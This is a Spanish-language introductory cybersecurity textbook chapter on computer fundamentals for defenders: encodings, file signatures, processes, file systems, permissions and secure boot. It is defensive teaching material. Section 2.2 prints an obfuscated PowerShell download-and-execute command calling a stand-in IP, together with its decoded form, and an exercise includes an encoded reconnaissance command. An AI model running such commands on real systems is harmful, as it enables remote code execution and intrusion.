# Capítulo 2. Cómo funciona un ordenador (visto por un defensor)

**Nivel:** 🟢 Principiante · **Tiempo estimado:** 4 horas · **Certificaciones relacionadas:** CompTIA ITF+ / A+, ISC2 CC, Security+

## Lo que aprenderás

- Las piezas de un ordenador y qué papel juegan en la seguridad.
- **Binario, hexadecimal, ASCII, UTF-8 y Base64**: los «idiomas» en que verás los datos cuando investigues.
- Qué es un **sistema operativo**, el **kernel**, el modo usuario y el modo núcleo.
- **Procesos, hilos, memoria, servicios** y por qué el malware se esconde en ellos.
- **Sistemas de ficheros**, permisos y **metadatos** (las huellas que deja todo).
- El **arranque** del equipo (BIOS/UEFI, Secure Boot, TPM) y por qué es un objetivo de ataque.
- **Virtualización y contenedores**.

---

## 2.1 Las piezas: el ordenador como una cocina

> 💡 **Analogía de la cocina de un restaurante.**
> - La **CPU** es el cocinero: ejecuta las recetas (instrucciones) a toda velocidad.
> - La **memoria RAM** es la encimera: ahí se pone lo que se está usando *ahora*. Es rápida, pero cuando se apaga el fogón (el equipo) se limpia.
> - El **disco** (SSD/HDD) es la despensa: guarda todo de forma permanente, pero ir a buscar algo es más lento.
> - El **sistema operativo** es el jefe de cocina: decide qué cocinero hace qué, quién usa la encimera y quién entra en la despensa.
> - Los **programas** son las recetas.
> - La **tarjeta de red** es la ventanilla por la que entran pedidos y salen platos.

| Componente | Función | Relevancia para seguridad |
|---|---|---|
| **CPU** | Ejecuta instrucciones | Vulnerabilidades de hardware (Spectre, Meltdown); extensiones de seguridad (NX, SGX, virtualización) |
| **RAM** | Memoria de trabajo volátil | Ahí viven contraseñas descifradas, claves, malware «sin fichero». **El forense de memoria** (cap. 29) la analiza |
| **Disco** | Almacenamiento persistente | Ficheros, logs, artefactos forenses; cifrado de disco (BitLocker, LUKS) |
| **Placa base / firmware** | BIOS/UEFI, arranque | Bootkits, ataques al firmware; Secure Boot |
| **TPM** | Chip criptográfico | Guarda claves de forma segura (BitLocker, Windows Hello, arranque medido) |
| **Tarjeta de red (NIC)** | Comunicación | Todo el tráfico entra y sale por aquí: monitorización de red |
| **Periféricos (USB…)** | Entrada/salida | Memorias USB con malware, *BadUSB*, exfiltración |

---

## 2.2 Cómo representa la información un ordenador

Un ordenador solo entiende **dos estados**: hay corriente o no hay corriente, **1** o **0**. Cada uno es un **bit**. Ocho bits forman un **byte**.

### Binario y decimal

En decimal usamos diez cifras (0–9) y cada posición vale diez veces más que la anterior. En binario solo hay dos (0 y 1) y cada posición vale el **doble**:

| Posición | 7 | 6 | 5 | 4 | 3 | 2 | 1 | 0 |
|---|---|---|---|---|---|---|---|---|
| Valor | 128 | 64 | 32 | 16 | 8 | 4 | 2 | 1 |
| Ejemplo: 11000000 | 1 | 1 | 0 | 0 | 0 | 0 | 0 | 0 |

`11000000` = 128 + 64 = **192**. Este número te sonará: es el primer byte de las IPs `192.168.x.x`. En el capítulo 3 lo usaremos para calcular subredes.

### Hexadecimal

Escribir binario es incómodo, así que se usa **hexadecimal** (base 16): cifras `0-9` y letras `A-F` (A=10 … F=15). Cada cifra hexadecimal equivale **exactamente a 4 bits**, así que un byte son siempre **dos cifras hex**.

| Decimal | Binario | Hex |
|---|---|---|
| 0 | 0000 0000 | 00 |
| 10 | 0000 1010 | 0A |
| 15 | 0000 1111 | 0F |
| 16 | 0001 0000 | 10 |
| 127 | 0111 1111 | 7F |
| 192 | 1100 0000 | C0 |
| 255 | 1111 1111 | FF |

Verás hexadecimal constantemente: en **hashes** (`e3b0c442…`), **direcciones MAC** (`00:1A:2B:3C:4D:5E`), direcciones **IPv6**, volcados de memoria y análisis de ficheros.

> 💡 **Truco.** La calculadora de Windows (modo *Programador*) y el comando `printf` en Linux convierten entre bases:
> ```bash
> $ printf '%d\n' 0xC0      # hex → decimal: 192
> $ printf '%x\n' 255       # decimal → hex: ff
> $ echo "obase=2; 192" | bc   # decimal → binario: 11000000
> ```

### Texto: ASCII y UTF-8

Para guardar texto, a cada carácter se le asigna un número. **ASCII** (1963) usa 7 bits: `A` = 65 = `0x41`, `a` = 97 = `0x61`, `0` = 48 = `0x30`, espacio = 32 = `0x20`. **UTF-8** amplía ASCII para representar cualquier idioma (la `ñ` ocupa dos bytes: `C3 B1`) y es la codificación dominante en Internet. Windows usa internamente **UTF-16LE** (cada carácter ASCII ocupa 2 bytes: `A` = `41 00`), lo cual es importante cuando busques cadenas en memoria o en comandos PowerShell codificados.

### Base64: la codificación favorita de los atacantes (y de todo el mundo)

**Base64** convierte cualquier dato binario en texto usando 64 caracteres seguros (`A–Z`, `a–z`, `0–9`, `+`, `/`, y `=` como relleno). Se usa legítimamente para adjuntos de correo, certificados, tokens web (JWT)… y **los atacantes la usan para ocultar comandos**.

> ⚠️ **Cuidado.** Base64 **no es cifrado**: cualquiera lo decodifica sin clave. Es como escribir un mensaje en otro alfabeto: oculta a simple vista, pero no protege.

Un ejemplo clásico que verás en alertas del EDR:

```powershell
powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3ADcALwBhAC4AcABzADEAJwApAA==
```

Para ver qué hace, decodificamos (recuerda: PowerShell `-enc` usa UTF-16LE):

```bash
$ echo 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3ADcALwBhAC4AcABzADEAJwApAA==' | base64 -d | iconv -f UTF-16LE -t UTF-8
IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.77/a.ps1')
```

![Decodificando un comando PowerShell ofuscado](capturas/base64-powershell.svg)

Traducción: «descarga un script de esa IP y ejecútalo en memoria (`IEX` = `Invoke-Expression`)». Es el patrón típico de un *downloader*. Acabas de hacer tu primer análisis de un indicador de ataque.

> 🧪 **Práctica 2.1.** La herramienta web **CyberChef** (<https://gchq.github.io/CyberChef>), creada por el GCHQ británico, es la «navaja suiza» del analista. Pega la cadena anterior, añade las recetas *From Base64* y *Decode text (UTF-16LE)* y verás el resultado. Descárgala y úsala **en local** cuando trabajes con datos reales de la empresa (no pegues datos sensibles en webs de terceros).

### Números mágicos: cómo saber qué es realmente un fichero

La extensión de un fichero (`.pdf`, `.jpg`) es solo una etiqueta que cualquiera puede cambiar. Lo que identifica de verdad el tipo es su **cabecera** o *magic number*: los primeros bytes.

| Tipo | Primeros bytes (hex) | En texto |
|---|---|---|
| Ejecutable de Windows (PE: `.exe`, `.dll`) | `4D 5A` | `MZ` |
| Ejecutable de Linux (ELF) | `7F 45 4C 46` | `.ELF` |
| PDF | `25 50 44 46` | `%PDF` |
| ZIP (y `.docx`, `.xlsx`, `.jar`, `.apk`) | `50 4B 03 04` | `PK..` |
| PNG | `89 50 4E 47` | `.PNG` |
| JPEG | `FF D8 FF` | |
| Documento Office antiguo (`.doc`, `.xls`) | `D0 CF 11 E0` | |
| Script | `23 21` | `#!` |

```bash
$ file factura.pdf
factura.pdf: PE32+ executable (GUI) x86-64, for MS Windows
$ xxd factura.pdf | head -3
```

![Un falso PDF que en realidad es un ejecutable](capturas/xxd-falso-pdf.svg)

> 🔍 **Detección.** Un fichero cuya extensión no coincide con su cabecera (un «PDF» que empieza por `MZ`) es una señal de alarma clarísima. Muchas pasarelas de correo y EDR lo comprueban automáticamente.

---

## 2.3 El sistema operativo

El **sistema operativo (SO)** es el software que gestiona el hardware y ofrece servicios a los programas. Los más importantes para ti: **Windows** (escritorio y Windows Server), **Linux** (servidores, nube, dispositivos), **macOS**, **Android** e **iOS**.

### Kernel y modo usuario

La CPU tiene **niveles de privilegio** (anillos). Simplificando:

- **Modo núcleo (kernel mode, ring 0):** el corazón del SO. Acceso total al hardware y a toda la memoria. Aquí viven el kernel y los **drivers**.
- **Modo usuario (user mode, ring 3):** donde se ejecutan los programas normales. No pueden tocar el hardware directamente; tienen que **pedírselo** al kernel mediante **llamadas al sistema** (*syscalls*).

```mermaid
flowchart TB
    subgraph U["Modo usuario (ring 3)"]
        A[Navegador] 
        B[Word]
        C[Malware 😈]
    end
    subgraph K["Modo núcleo (ring 0)"]
        KR[Kernel<br/>gestión de memoria, procesos, ficheros, red]
        D[Drivers]
    end
    HW[(Hardware<br/>CPU · RAM · disco · red)]
    A -- syscall --> KR
    B -- syscall --> KR
    C -- syscall --> KR
    KR --> D --> HW
```

> 💡 **Analogía.** El modo usuario son los clientes de un banco: pueden pedir cosas en la ventanilla, pero no entrar a la cámara acorazada. El kernel es el personal del banco con llave de la cámara. Un **rootkit** de kernel es un atracador que ha conseguido uniforme y llaves de empleado: puede mentir a todos (ocultar ficheros, procesos, conexiones).

Por eso:

- Los **drivers maliciosos o vulnerables** son tan peligrosos (técnica BYOVD, *Bring Your Own Vulnerable Driver*, usada por ransomware para desactivar EDR).
- Los **EDR modernos** tienen componentes en el kernel para ver lo que hacen los procesos.
- Las llamadas al sistema son una fuente de telemetría excelente (Sysmon en Windows, auditd/eBPF en Linux).

---

## 2.4 Procesos, hilos y servicios

Un **programa** es un fichero en disco (una receta). Un **proceso** es ese programa **en ejecución** (el plato cocinándose), con su propia memoria, sus permisos (los del usuario que lo lanzó) y un identificador único, el **PID**.

Cada proceso tiene un **proceso padre** que lo creó. Esto forma un **árbol de procesos**, que es una de las herramientas más poderosas del analista.

```mermaid
flowchart TD
    E[explorer.exe<br/>escritorio del usuario] --> O[outlook.exe]
    O --> W[winword.exe<br/>abre el adjunto]
    W --> P[powershell.exe -enc ...]
    P --> R[rundll32.exe malware.dll]
    style W fill:#fde68a
    style P fill:#fca5a5
    style R fill:#f87171
```

> 🔍 **Detección.** ¿Por qué un documento de Word (`winword.exe`) iba a lanzar PowerShell? Ningún usuario normal hace eso. Esta **relación padre-hijo anómala** es uno de los indicadores más clásicos de un adjunto malicioso con macros. Las reglas de **Attack Surface Reduction** de Microsoft Defender bloquean precisamente esto (cap. 10).

| Concepto | Qué es | Comandos para verlo |
|---|---|---|
| **Proceso** | Programa en ejecución con PID | Linux: `ps aux`, `top`, `htop`, `pstree -p` · Windows: Administrador de tareas, `tasklist`, `Get-Process` |
| **Hilo** (*thread*) | Unidad de ejecución dentro de un proceso | `ps -eLf` · Process Explorer |
| **Servicio / demonio** | Proceso que corre en segundo plano, normalmente al arrancar | Linux: `systemctl list-units --type=service` · Windows: `services.msc`, `Get-Service` |
| **Tarea programada** | Programa que se ejecuta en un momento dado | Linux: `crontab -l`, `systemctl list-timers` · Windows: `schtasks /query`, `Get-ScheduledTask` |

> ⚠️ **Cuidado.** Servicios, tareas programadas, claves de registro *Run* y crons son los mecanismos de **persistencia** favoritos de los atacantes: así sobreviven a un reinicio. En cualquier investigación los revisarás.

### Ver procesos en Linux y en Windows

```bash
$ ps -eo pid,ppid,user,cmd --forest | head -20
$ pstree -p -a
```

```powershell
PS C:\> Get-CimInstance Win32_Process | Select-Object ProcessId,ParentProcessId,Name,CommandLine | Format-Table -AutoSize
```

![Árbol de procesos en Linux](capturas/ps-forest.svg)

### La memoria de un proceso

Cada proceso cree tener toda la memoria para él (**memoria virtual**); el SO traduce esas direcciones a la RAM real. Dentro hay zonas: código, datos, **pila** (*stack*) y **montón** (*heap*). Los famosos **desbordamientos de búfer** (*buffer overflows*) consisten en escribir más datos de los que caben en una zona para sobrescribir otras y desviar la ejecución.

Las defensas modernas contra eso:

| Defensa | Qué hace |
|---|---|
| **DEP / NX** | Marca zonas de datos como **no ejecutables** |
| **ASLR** | Coloca el código y los datos en **direcciones aleatorias** en cada ejecución |
| **Stack canaries** | Pone un valor «trampa» antes de la dirección de retorno; si cambia, el programa aborta |
| **CFG / CET** | Controlan que los saltos de ejecución vayan solo a destinos válidos |

No necesitas saber explotar estas vulnerabilidades, pero sí saber que existen estas protecciones y comprobar que están activas (por ejemplo, con *Exploit Protection* de Windows, cap. 10).

### Malware «sin fichero» (*fileless*)

Algunos ataques **nunca escriben un ejecutable en disco**: viven solo en memoria (como el ejemplo de `IEX ... DownloadString` anterior) o usan herramientas legítimas del sistema (**LOLBins**, *Living Off the Land Binaries*: `powershell`, `certutil`, `mshta`, `rundll32`, `wmic`…). Por eso el antivirus tradicional basado en ficheros ya no es suficiente y necesitamos **EDR** y **forense de memoria**.

---

## 2.5 Ficheros, sistemas de ficheros y metadatos

Un **sistema de ficheros** organiza los datos del disco en ficheros y carpetas.

| Sistema | Usado en | Características de seguridad |
|---|---|---|
| **NTFS** | Windows | Permisos ACL, cifrado EFS, **flujos alternativos de datos (ADS)**, diario `$UsnJrnl`, tabla `$MFT` (oro forense) |
| **ext4** | Linux | Permisos Unix, atributos (`chattr +i`), diario |
| **XFS / Btrfs** | Linux (servidores) | Instantáneas (Btrfs), cuotas |
| **APFS** | macOS / iOS | Cifrado nativo, instantáneas |
| **FAT32 / exFAT** | USB, tarjetas SD | **Sin permisos**: cualquiera lee todo |

### Metadatos y marcas de tiempo (MACB)

Cada fichero guarda, además de su contenido, información sobre sí mismo: propietario, tamaño, permisos y **marcas de tiempo**. En forense se habla de **MACB**:

| Letra | Significado |
|---|---|
| **M** – Modified | Última modificación del contenido |
| **A** – Accessed | Último acceso (lectura) — a menudo desactivado o impreciso por rendimiento |
| **C** – Changed | Cambio de metadatos (Linux: `ctime`) / en NTFS, cambio de la entrada MFT |
| **B** – Born | Creación (*birth*) |

```bash
$ stat /etc/passwd
```

> ⚠️ **Cuidado.** Los atacantes modifican las marcas de tiempo para despistar (**timestomping**). En NTFS, la `$MFT` guarda dos juegos de marcas (`$STANDARD_INFORMATION` y `$FILE_NAME`); si no cuadran, sospecha. Lo veremos en el capítulo 29.

### Flujos alternativos de datos (ADS) y la «Marca de la Web»

NTFS permite que un fichero tenga varios «flujos» de datos ocultos. Windows usa uno, llamado `Zone.Identifier`, para marcar los ficheros **descargados de Internet** (*Mark of the Web*, MOTW). Gracias a esa marca, Office abre los documentos en *Vista protegida* y SmartScreen avisa.

```powershell
PS C:\Users\ana\Downloads> Get-Content .\factura.docm -Stream Zone.Identifier
[ZoneTransfer]
ZoneId=3
ReferrerUrl=https://correo.ejemplo.com/
HostUrl=https://descargas.ejemplo.net/factura.docm
```

`ZoneId=3` significa «Internet». Por eso muchos atacantes envían el malware dentro de ficheros **ISO, IMG o VHD**: al montarlos, los ficheros de dentro históricamente no heredaban la marca. Microsoft lo ha ido corrigiendo, pero es un ejemplo perfecto del juego del gato y el ratón.

---

## 2.6 Usuarios, permisos y privilegios

Todo proceso se ejecuta **en nombre de un usuario** y hereda sus permisos. Por eso es tan importante el **mínimo privilegio**: si un usuario sin privilegios abre un adjunto malicioso, el daño queda limitado a lo que ese usuario puede hacer.

| | Linux | Windows |
|---|---|---|
| Superusuario | `root` (UID 0) | `Administrador`, grupo *Administradores*; `SYSTEM` (aún más poderoso) |
| Identificador de usuario | UID / GID | **SID** (p. ej., `S-1-5-21-…-500` = administrador local) |
| Elevar privilegios | `sudo`, `su` | UAC («¿Desea permitir…?»), *Ejecutar como administrador* |
| Permisos de ficheros | `rwx` para propietario/grupo/otros + ACL | ACL con ACE (permitir/denegar) por usuario/grupo |
| Cuentas de servicio | `www-data`, `nobody`, `mysql` | `LocalService`, `NetworkService`, cuentas gestionadas (gMSA) |

**Escalada de privilegios** es cuando un atacante pasa de un usuario normal a administrador/root. Es uno de los pasos centrales de casi cualquier intrusión, y lo estudiaremos en Linux (cap. 8), Windows (cap. 10) y Active Directory (cap. 12).

---

## 2.7 El arranque: BIOS, UEFI, Secure Boot y TPM

```mermaid
sequenceDiagram
    participant F as Firmware UEFI
    participant SB as Secure Boot
    participant BL as Cargador de arranque<br/>(bootmgr / GRUB)
    participant K as Kernel del SO
    participant ELAM as Antimalware de<br/>arranque temprano
    participant S as Servicios y usuario
    F->>SB: ¿Firma del cargador válida?
    SB-->>F: ✔ firmado por clave de confianza
    F->>BL: Ejecuta el cargador
    BL->>K: Carga el kernel (firmado)
    K->>ELAM: Arranca el driver antimalware primero
    ELAM->>K: Clasifica los drivers (bueno/malo)
    K->>S: Inicia servicios, login
    Note over F,K: El TPM va «midiendo» (hash) cada paso:<br/>arranque medido / atestación
```

| Tecnología | Qué hace | Ataque que previene |
|---|---|---|
| **UEFI** | Firmware moderno que sustituye a la BIOS | — |
| **Secure Boot** | Solo arranca cargadores y kernels **firmados** con claves de confianza | Bootkits (malware que se carga antes que el SO) |
| **TPM 2.0** | Chip que guarda claves y «mide» el arranque | Robo de claves; manipulación del arranque (BitLocker no desbloquea si el arranque cambió) |
| **Measured Boot / atestación** | Registra hashes de cada componente del arranque | Permite demostrar a un servidor remoto que el equipo arrancó limpio |
| **ELAM** | El antimalware arranca antes que otros drivers | Rootkits de arranque |

> 📌 **Clave.** Existen bootkits UEFI reales (por ejemplo, **BlackLotus**, 2023, capaz de saltarse Secure Boot en sistemas sin parchear). Mantener el firmware y las listas de revocación de Secure Boot (DBX) actualizadas es parte del bastionado.

---

## 2.8 Virtualización y contenedores

**Virtualizar** es ejecutar varios «ordenadores» (máquinas virtuales, **VM**) dentro de uno físico. Lo hace un **hipervisor**:

- **Tipo 1** (*bare metal*): se instala directamente sobre el hardware. VMware ESXi, Microsoft Hyper-V, Proxmox (KVM), Xen. Es lo que usan los centros de datos y la nube.
- **Tipo 2** (*hosted*): un programa dentro de tu SO. VirtualBox, VMware Workstation. Ideal para tu laboratorio (cap. 6).

Los **contenedores** (Docker, Podman) son más ligeros: no virtualizan el hardware sino que **aíslan procesos** que comparten el mismo kernel. Arrancan en milisegundos y son la base de las aplicaciones modernas y de Kubernetes (cap. 22).

```mermaid
flowchart TB
    subgraph VM["Máquinas virtuales"]
      direction TB
      A1[App A] --> G1[SO invitado completo]
      A2[App B] --> G2[SO invitado completo]
      G1 --> H[Hipervisor]
      G2 --> H
      H --> HW1[(Hardware)]
    end
    subgraph CT["Contenedores"]
      direction TB
      C1[App A + librerías] --> RT[Motor de contenedores]
      C2[App B + librerías] --> RT
      RT --> K[Kernel del SO anfitrión compartido]
      K --> HW2[(Hardware)]
    end
```

| | Máquina virtual | Contenedor |
|---|---|---|
| Aislamiento | Fuerte (SO completo propio) | Más débil (kernel compartido) |
| Tamaño / arranque | GB / minutos | MB / segundos |
| Riesgo típico | Escape del hipervisor (raro, muy grave) | Escape del contenedor, contenedores privilegiados, imágenes con vulnerabilidades |
| Uso en seguridad | Laboratorios, *sandboxes* de malware, segmentación | Microservicios; herramientas de análisis desechables |

> 💡 **Analogía.** Las VM son **casas independientes** en una urbanización: cada una con sus cimientos, tuberías y tejado. Los contenedores son **pisos** en un mismo edificio: comparten cimientos y tuberías (el kernel); son más baratos y rápidos de montar, pero si alguien rompe una tubería común, afecta a todos.

---

## 2.9 Software, scripts y lenguajes que verás

No necesitas ser programador, pero **sí leer** scripts con soltura. Prioriza:

| Lenguaje | Por qué lo necesitas |
|---|---|
| **Bash** | Administración y análisis en Linux; *one-liners* para procesar logs |
| **PowerShell** | Administración de Windows/AD/Azure/M365; muy usado por atacantes |
| **Python** | Automatización, análisis de datos, herramientas de seguridad, integración con APIs |
| **SQL / KQL / SPL** | Consultar SIEM y bases de datos (cap. 25) |
| **YAML / JSON** | Reglas Sigma, configuraciones cloud, Kubernetes, logs estructurados |
| **Regex** (expresiones regulares) | Buscar patrones en cualquier herramienta |

Ejemplo de *one-liner* que usarás mil veces: contar las IPs que más fallan al iniciar sesión por SSH.

```bash
$ grep "Failed password" /var/log/auth.log | grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort | uniq -c | sort -rn | head
```

Lo descompondremos pieza a pieza en el capítulo 7.

---

## 2.10 Práctica integrada

> 🧪 **Práctica 2.2 — Detective de ficheros.**
> 1. En Linux, crea un fichero de texto, cámbiale la extensión a `.pdf` y compruébalo con `file`.
> 2. Mira su cabecera con `xxd fichero | head`.
> 3. Calcula su hash: `sha256sum fichero`. Cambia una sola letra y vuelve a calcularlo. ¿Qué observas? (Lo explicaremos en el capítulo 4).

> 🧪 **Práctica 2.3 — Árbol de procesos.**
> 1. En Linux: `pstree -p -a | less`. Identifica `systemd` (PID 1) como raíz.
> 2. En Windows, descarga **Process Explorer** de Sysinternals (Microsoft). Activa *View → Show Process Tree*. Abre Word y desde él una macro o un enlace: observa qué procesos hijos aparecen.
> 3. Pregunta de analista: ¿qué procesos te parecerían raros como hijos de `winword.exe`, `excel.exe` u `outlook.exe`?

> 🧪 **Práctica 2.4 — Decodificación.** Decodifica con `base64 -d` o CyberChef la cadena `d2hvYW1pICYmIGlwY29uZmlnIC9hbGw=`. ¿Qué haría ese comando? ¿Por qué un atacante lo ejecutaría nada más entrar? (Pista: «reconocimiento»).

## Resumen

- El ordenador procesa **bits**; los verás como binario, **hexadecimal**, texto (ASCII/UTF-8/UTF-16LE) y **Base64**. Base64 no es cifrado.
- El tipo real de un fichero lo indica su **cabecera** (*magic number*), no la extensión.
- El **kernel** tiene control total; los programas piden recursos mediante **syscalls**. Drivers y rootkits operan en el kernel.
- Los **procesos** forman árboles padre-hijo; las relaciones anómalas son indicadores clave.
- Servicios, tareas programadas y claves de autoarranque son vías de **persistencia**.
- Los metadatos (marcas **MACB**, ADS, MOTW) son pistas forenses.
- **Secure Boot + TPM** protegen el arranque; la **virtualización** y los **contenedores** aíslan cargas con distinto nivel de fortaleza.

## Autoevaluación

1. Convierte `0xFF` a decimal y `10101000` a decimal.
2. Un fichero se llama `nomina.xlsx` y su cabecera es `4D 5A`. ¿Qué es en realidad?
3. ¿Por qué Base64 no protege la confidencialidad?
4. ¿Por qué es sospechoso que `excel.exe` lance `cmd.exe`?
5. Nombra tres mecanismos de persistencia en Windows y dos en Linux.
6. ¿Qué diferencia de aislamiento hay entre una VM y un contenedor?
7. ¿Qué hace Secure Boot? ¿Y el TPM en el arranque medido?

<details>
<summary><strong>Soluciones</strong></summary>

1. `0xFF` = 255; `10101000` = 128 + 32 + 8 = 168.
2. Un **ejecutable de Windows** (PE, `MZ`) disfrazado de hoja de cálculo.
3. Porque es una **codificación** reversible sin clave: cualquiera puede decodificarlo.
4. Porque un usuario legítimo casi nunca necesita que una hoja de cálculo abra una consola; suele indicar una macro o exploit malicioso.
5. Windows: servicios, tareas programadas, claves `Run`/`RunOnce` del registro, carpeta *Inicio*, suscripciones WMI. Linux: cron, servicios systemd, `~/.bashrc`, claves SSH autorizadas.
6. La VM tiene su propio kernel (aislamiento fuerte); el contenedor comparte el kernel del anfitrión (aislamiento más débil).
7. Secure Boot solo permite arrancar componentes firmados por claves de confianza. El TPM registra hashes de cada fase del arranque para poder verificar (localmente o en remoto) que no se ha manipulado.
</details>

## Referencias

- CompTIA A+ / ITF+ objetivos de examen.
- Microsoft Learn, *Secure the Windows boot process*.
- Mark Russinovich, *Windows Internals* (7.ª ed.) — referencia avanzada.
- GCHQ, *CyberChef*: <https://gchq.github.io/CyberChef>
- Gary Kessler, *File Signatures Table*: <https://www.garykessler.net/library/file_sigs.html>
